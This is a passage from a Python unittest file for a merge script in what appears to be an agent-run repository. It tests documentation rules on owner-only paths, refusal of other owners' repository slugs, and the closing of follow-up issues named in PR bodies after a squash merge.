        self.assertNotRegex(doc, r"same patch")

    R6_ALLOWLIST = (
        r"kind `general` is fail-closed \(owner decision, #15 comment 7058755858, replacing ruling 1 of #15 comment 7019683156\): only kotlin "
        r"sources and tests under `app/src/` and `core/<module>/src/`, app resources and docs files that are not owner-only may merge as "
        r"`general`; every other path, including config, dotfiles, build scripts, workflows, `firebase/` and `scripts/`, is owner-only by default"
    )

    R7_RISK = (
        r"also owner-only for `general`: kotlin outside `dk/bjarkebjarke/tally/`, a `testing/` package under it "
        r"outside `core/testing`, kotest `projectconfig` and "
        r"`packageconfig` classes, every `lint\.xml` and `lint-baseline\.xml`, `res/xml/` and its qualified forms such as `res/xml-v31/`, "
        r"a values alias of an xml resource, and `docs/collaborating\.md`\. `docs/tasks\.toml` merges as `general` only when the diff "
        r"changes nothing but the `status` and `pr` lines of agent tasks and a status changes only from todo to done "
        r"\(owner decision, #15 comments 7059534826 and 7062026912\)\. "
        r"residual risk: a path list cannot stop every test-weakening change inside source directories, so the pr reviewer stays the main defence"
    )

    def test_docs_record_the_r7_rules_and_the_residual_risk(self):
        doc = re.sub(r"\s+", " ", self.read("docs/ORCHESTRATION.md")).lower()
        self.assertRegex(doc, self.R7_RISK)
        self.assertNotRegex(doc.replace("also owner-only for `general`", "also allowed for `general`"), self.R7_RISK)
        self.assertNotRegex(doc.replace("so the pr reviewer stays the main defence", "so no reviewer is needed"), self.R7_RISK)

    def test_docs_record_the_allowlist_without_the_interim_route(self):  # owner decision #15 7058755858, R2-04
        doc = re.sub(r"\s+", " ", self.read("docs/ORCHESTRATION.md")).lower()
        self.assertNotRegex(doc, r"until kind `owner-batch` exists|merged by hand under d1 and d2")
        self.assertRegex(doc, self.R6_ALLOWLIST)

    def test_the_allowlist_pin_fails_when_the_sentence_is_reversed(self):  # a later 'owner-only' elsewhere must not satisfy it
        doc = re.sub(r"\s+", " ", self.read("docs/ORCHESTRATION.md")).lower()
        self.assertNotRegex(doc.replace("is owner-only by default", "may merge as `general`"), self.R6_ALLOWLIST)
        self.assertNotRegex(doc.replace("is fail-closed", "is open"), self.R6_ALLOWLIST)

    def test_docs_say_an_approval_may_sit_on_the_current_or_the_previous_state_issue(self):  # M1-78
        doc = re.sub(r"\s+", " ", self.read("docs/ORCHESTRATION.md"))
        self.assertIn(
            "it must be the owner's account, on the current or the previous state issue (found by the label `orchestrator-state`, §3.4) and unedited", doc
        )
        for rel in ("docs/ORCHESTRATION.md", "docs/DECISIONS.md", "agents/prompts/orchestrator.md"):
            with self.subTest(rel=rel):  # M2-138.1: the pointer and its PR are gone
                self.assertNotRegex(self.read(rel), r"STATE_ISSUE|pointer[ -]PR|(rotation|state issue) pointer|move the pointer")
        self.assertNotIn("it must be the owner's account, on #15 and unedited", doc)

    def test_docs_describe_the_merge_race_check(self):  # M1-220
        for rel in ("docs/ORCHESTRATION.md", "docs/BRANCH-PROTECTION.md"):
            doc = re.sub(r"\s+", " ", self.read(rel))
            with self.subTest(rel=rel):
                self.assertRegex(doc, r"merge base of the PR head and `main`")
                self.assertIn("merge main into the PR and let CI run", doc)
        decisions = self.read("docs/DECISIONS.md")
        self.assertIn("**MG4 Up to date off.**", decisions)  # M1-220 removes nothing from it

    def test_the_check_is_not_said_to_be_the_commit_ci_saw(self):  # R1-03: CI runs on refs/pull/N/merge, so the merge base is at or before what it saw
        for rel in ("scripts/merge_ready.py", "docs/ORCHESTRATION.md", "docs/BRANCH-PROTECTION.md", "docs/tasks.toml"):
            text = re.sub(r"\s+", " ", self.read(rel))
            with self.subTest(rel=rel):
                self.assertNotRegex(text, r"(?i)(?:the )?commit (?:its|the PR's) CI (?:saw|ran on)")
                self.assertNotRegex(text, r"(?i)\b3000 files")
        for rel in ("scripts/merge_ready.py", "docs/ORCHESTRATION.md"):
            with self.subTest(rel=rel):
                self.assertRegex(re.sub(r"\s+", " ", self.read(rel)), r"at or before (?:what|the commit) (?:its )?CI saw")
                self.assertRegex(re.sub(r"\s+", " ", self.read(rel)), r"300 files")

    def test_the_task_row_exists_and_is_done(self):  # M1-220
        row = tomllib.loads(self.read("docs/tasks.toml"))["task"]
        row = next(t for t in row if t["id"] == "M1-220")
        self.assertEqual((row["milestone"], row["status"], row["assignee"], row["risk"], row["depends_on"]), ("M1", "done", "implementer", "normal", []))
        self.assertIn("7562826131", row["notes"])
        self.assertIn("#742", row["notes"])

    def test_wiring_helper_ignores_commented_lines(self):
        self.assertEqual(self.active("# step x\n  run: y\n"), ["run: y"])


class RepositoryTests(unittest.TestCase):
    """M1-85: no slug in the script; without a `repo` argument main() asks scripts/repo_slug.py, and a failure there refuses before any call."""

    def test_without_a_repo_argument_the_slug_comes_from_repo_slug(self):
        api = make_api()
        with mock.patch.object(repo_slug, "resolve", return_value=REPO) as resolve:
            code, text = go(api, repo=None)
        resolve.assert_called_once_with(owner="bondo")
        self.assertEqual((code, [m[0] for m in api.merged]), (0, [f"repos/{REPO}/pulls/{N}/merge"]), text)
        with (
            mock.patch.object(repo_slug, "resolve", return_value="bondo/renamed-repo"),
            mock.patch.object(merge_ready, "evaluate", return_value=({}, ["stop here"])) as evaluate,
        ):
            code, text = go(make_api(), repo=None)
        self.assertEqual((code, evaluate.call_args.args[1]), (1, "bondo/renamed-repo"), text)

    def test_a_repository_of_another_owner_is_refused_before_any_call(self):
        """The guard does not deny `git remote set-url`, so the merge pins the owner as the wrappers do (a rename keeps it)."""
        for slug in ("mallory/listicles2", "bondo-evil/tally", "Bondo/tally"):
            api = make_api()
            with self.subTest(slug=slug), mock.patch.dict(os.environ, {"GITHUB_REPOSITORY": slug}):
                code, text = go(api, repo=None)
                self.assertEqual((code, api.requested, api.merged), (1, [], []), text)
                self.assertIn("owner", text)

    def test_an_unresolvable_repository_fails_loudly_before_any_call(self):
        api = make_api()
        with mock.patch.object(repo_slug, "resolve", side_effect=repo_slug.RepoSlugError("no origin remote")):
            code, text = go(api, repo=None)
        self.assertEqual((code, api.requested, api.merged), (1, [], []))
        self.assertIn("merge_ready: no origin remote", text)

    def test_the_fixtures_do_not_depend_on_github_repository(self):
        """CI sets GITHUB_REPOSITORY to the real slug after a rename; tests pass `repo`, so any value (or none) gives the same result."""
        for env in ({"GITHUB_REPOSITORY": "bondo/tally"}, {"GITHUB_REPOSITORY": "octo-org/other"}, {}):
            api = make_api()
            with self.subTest(env=env), mock.patch.dict(os.environ, env):  # restores the environment afterwards
                if not env:
                    os.environ.pop("GITHUB_REPOSITORY", None)
                self.assertEqual(go(api)[0], 0)
                self.assertEqual([m[0] for m in api.merged], [f"repos/{REPO}/pulls/{N}/merge"])

    def test_the_module_keeps_no_repository_constant(self):
        self.assertFalse(hasattr(merge_ready, "REPO"))


FOLLOW_UP = {"state": "open", "labels": [{"name": "follow-up"}, {"name": "target:M1"}]}
MERGE_SHA = "d" * 40  # what FakeApi.put answers
FOOTER = "---\n_Generated by [Claude Code](https://claude.ai/code)_"


def issue_api(body, issues=None):
    """A merge-ready PR whose body is `body`; `issues` maps a number to its issue object (default: an open follow-up for any named one)."""
    api = make_api(body=body)
    for num, issue in (issues or {}).items():
        api.data[f"repos/{REPO}/issues/{num}"] = issue
    return api


class CloseFollowUpsTests(unittest.TestCase):
    """M1-271: after a successful squash merge, the open follow-ups the PR body names are closed as completed; nothing there can fail the merge."""

    def closed(self, api):
        return [p.rsplit("/", 1)[-1] for m, p, f in api.sent if m == "PATCH"]

    def test_a_closing_keyword_closes_the_open_follow_up_as_completed_with_a_comment(self):
        for keyword in ("Closes", "closes", "Fixes", "Resolves", "Fixed", "Resolved", "Closes:"):
            with self.subTest(keyword=keyword):
                api = issue_api(f"Does a thing.\n\n{keyword} #12", {12: FOLLOW_UP})
                out, err = io.StringIO(), io.StringIO()
                code = merge_ready.main([str(N), SHA, "working-draft-docs"], api=api, out=out, err=err, resolver=fake_resolver(), repo=REPO)
                self.assertEqual(code, 0, err.getvalue())
                self.assertEqual(len(api.merged), 1)
                patch = (m for m in api.sent if m[0] == "PATCH")
                self.assertEqual(next(patch), ("PATCH", f"repos/{REPO}/issues/12", {"state": "closed", "state_reason": "completed"}))
                comment = next(m for m in api.sent if m[1].endswith("/issues/12/comments"))
                self.assertEqual(comment[0], "POST")
                body = comment[2]["body"]
                self.assertEqual(len(body.split("\n\n---")[0].splitlines()), 1, "a one-line comment, then the footer")
                self.assertIn(f"PR #{N}", body)
                self.assertIn(MERGE_SHA, body)
                self.assertTrue(body.endswith(FOOTER), body)
                self.assertIn("squash-merged PR", out.getvalue())
                self.assertRegex(out.getvalue(), r"closed follow-up #12\b")
                self.assertEqual(err.getvalue(), "")

    def test_see_on_a_line_of_its_own_closes_but_inside_a_sentence_does_not(self):
        body = "Adds the thing.\n\nsee #12\n  See #13.\nPlease see #14 for the background.\nsee #15 and #16\nWe see #17"
        api = issue_api(body, {n: FOLLOW_UP for n in range(12, 18)})
        self.assertEqual(go(api)[0], 0)
        self.assertEqual(self.closed(api), ["12", "13"])

    def test_every_named_issue_is_closed_once_in_order_and_the_pr_itself_never(self):
        api = issue_api(f"Closes #30, fixes #31\nResolves #30\nsee #32\nCloses #{N}", {n: FOLLOW_UP for n in (30, 31, 32, N)})
        self.assertEqual(go(api)[0], 0)
        self.assertEqual(self.closed(api), ["30", "31", "32"])

    def test_a_closing_word_inside_a_code_span_or_block_names_nothing(self):  # GitHub does not close for code either (R1-03)
        for body in ("The digest lists `Closes #12` as drift.", "Example:\n```\nCloses #12\n```\ndone", "```text\nsee #12\n```", "`see #12`"):
            with self.subTest(body=body):
                self.assertEqual(merge_ready.named_issues(body, N), [], body)
        self.assertEqual(merge_ready.named_issues("Uses `x`.\n\nCloses #12\n\nand `y`", N), [12])

    def test_a_word_that_only_ends_in_a_keyword_or_a_digit_run_is_not_a_closing_keyword(self):
        api = issue_api("Encloses #40, prefixes #41, closes #42abc, closes\n#43, closes #", {n: FOLLOW_UP for n in range(40, 44)})
        self.assertEqual(go(api)[0], 0)
        self.assertEqual((api.sent, api.requested.count(f"repos/{REPO}/issues/40")), ([], 0))

    def test_an_issue_without_the_follow_up_label_is_not_closed(self):
        api = issue_api("Closes #12", {12: {"state": "open", "labels": [{"name": "bug"}, {"name": "target:M1"}]}})
        self.assertEqual(go(api)[0], 0)
        self.assertEqual(api.sent, [])

    def test_an_owner_titled_issue_is_never_closed_even_with_the_label(self):  # owner request: GitHub auto-close is off on purpose; never an [owner] issue
        for title in ("[owner] decide the thing", "[Owner] decide the thing", "  [OWNER] x"):
            with self.subTest(title=title):
                api = issue_api("Closes #12", {12: {**FOLLOW_UP, "title": title}})
                self.assertEqual((go(api)[0], api.sent), (0, []))

    def test_a_reference_to_another_repository_is_not_closed(self):
        body = "Closes other/repo#12\nFixes bondo/tally#13\nsee other/repo#14\nResolves https://github.com/other/repo/issues/15"
        api = issue_api(body, {n: FOLLOW_UP for n in range(12, 16)})
        self.assertEqual((go(api)[0], api.sent), (0, []))
        self.assertFalse([p for p in api.requested if "/issues/" in p])

    def test_an_already_closed_issue_is_skipped_without_a_comment(self):
        api = issue_api("Closes #12", {12: {**FOLLOW_UP, "state": "closed"}})
        code, text = go(api)
        self.assertEqual((code, api.sent), (0, []), text)
        self.assertNotIn("closed follow-up", text)

    def test_a_pull_request_with_the_label_is_not_closed(self):  # the issues API answers for a PR number too
        api = issue_api("Closes #12", {12: {**FOLLOW_UP, "pull_request": {"url": "x"}}})
        self.assertEqual((go(api)[0], api.sent), (0, []))

    def test_a_refused_merge_closes_nothing_and_reads_no_issue(self):
        api = issue_api("Closes #12", {12: FOLLOW_UP})
        api.data[f"repos/{REPO}/pulls/{N}"]["mergeable_state"] = "blocked"
        code, text = go(api)
        self.assertEqual((code, api.merged, api.sent), (1, [], []), text)
        self.assertNotIn(f"repos/{REPO}/issues/12", api.requested)

    def test_a_body_naming_nothing_makes_no_issue_call(self):
        api = issue_api("Refreshes section 4. See issue 15. See #3 for details.")
        self.assertEqual(go(api)[0], 0)
        self.assertFalse([p for p in api.requested if "/issues/" in p])

    def test_a_failure_to_close_warns_and_never_fails_or_undoes_the_merge(self):
        class Broken(FakeApi):
            def send(self, method, path, fields):
                raise merge_ready.ApiError(f"gh api {path}: Forbidden (HTTP 403)")

        for broken in ("send", "get", "unreadable"):
            with self.subTest(broken=broken):
                api = issue_api("Closes #12\nCloses #13", {12: FOLLOW_UP, 13: FOLLOW_UP})
                if broken == "send":
                    api.__class__ = Broken
                elif broken == "get":
                    del api.data[f"repos/{REPO}/issues/12"]  # an unreadable issue: the next one is still tried
                else:
                    api.data[f"repos/{REPO}/issues/12"] = "not an issue object"
                out, err = io.StringIO(), io.StringIO()
                code = merge_ready.main([str(N), SHA, "working-draft-docs"], api=api, out=out, err=err, resolver=fake_resolver(), repo=REPO)
                self.assertEqual((code, len(api.merged)), (0, 1), err.getvalue())
                self.assertIn("squash-merged PR", out.getvalue())
                self.assertRegex(err.getvalue(), r"merge_ready: warning: .*#12")
                if broken != "send":
                    self.assertEqual(self.closed(api), ["13"])

    def test_a_comment_that_cannot_be_posted_is_a_warning_after_the_close(self):
        class NoComment(FakeApi):
            def send(self, method, path, fields):
                if method == "POST":
                    raise merge_ready.ApiError("gh api: Not Found (HTTP 404)")
                return super().send(method, path, fields)

        api = issue_api("Closes #12", {12: FOLLOW_UP})
        api.__class__ = NoComment
        out, err = io.StringIO(), io.StringIO()
        code = merge_ready.main([str(N), SHA, "working-draft-docs"], api=api, out=out, err=err, resolver=fake_resolver(), repo=REPO)
        self.assertEqual((code, self.closed(api)), (0, ["12"]))
        self.assertRegex(err.getvalue(), r"warning: .*#12.*comment")

    def test_the_named_issues_of_random_bodies_are_exactly_the_closing_lines(self):  # property: prose around the lines never changes the answer
        import random

        rng = random.Random(271)
        prose = ["Adds a thing.", "We see #9 here.", "Please see #8 for details.", "Encloses #7", "closes #", "refs #6", "Fixed the bug in #5 quickly"]
        for _ in range(200):
            want = rng.sample(range(100, 200), rng.randint(0, 4))
            lines = [(f"{rng.choice(['Closes', 'fixes', 'Resolves', 'see'])} #{n}", n) for n in want]
            parts = [(p, None) for p in rng.sample(prose, rng.randint(0, 4))] + lines
            rng.shuffle(parts)
            body = "\n".join(text for text, _ in parts)
            order = [n for text, n in parts if n is not None]
            self.assertEqual(merge_ready.named_issues(body, N), order, body)

    def test_the_repository_footer_text_is_the_one_the_process_docs_name(self):
        self.assertTrue(merge_ready.FOOTER.endswith("_Generated by [Claude Code](https://claude.ai/code)_"))


if __name__ == "__main__":
    unittest.main()
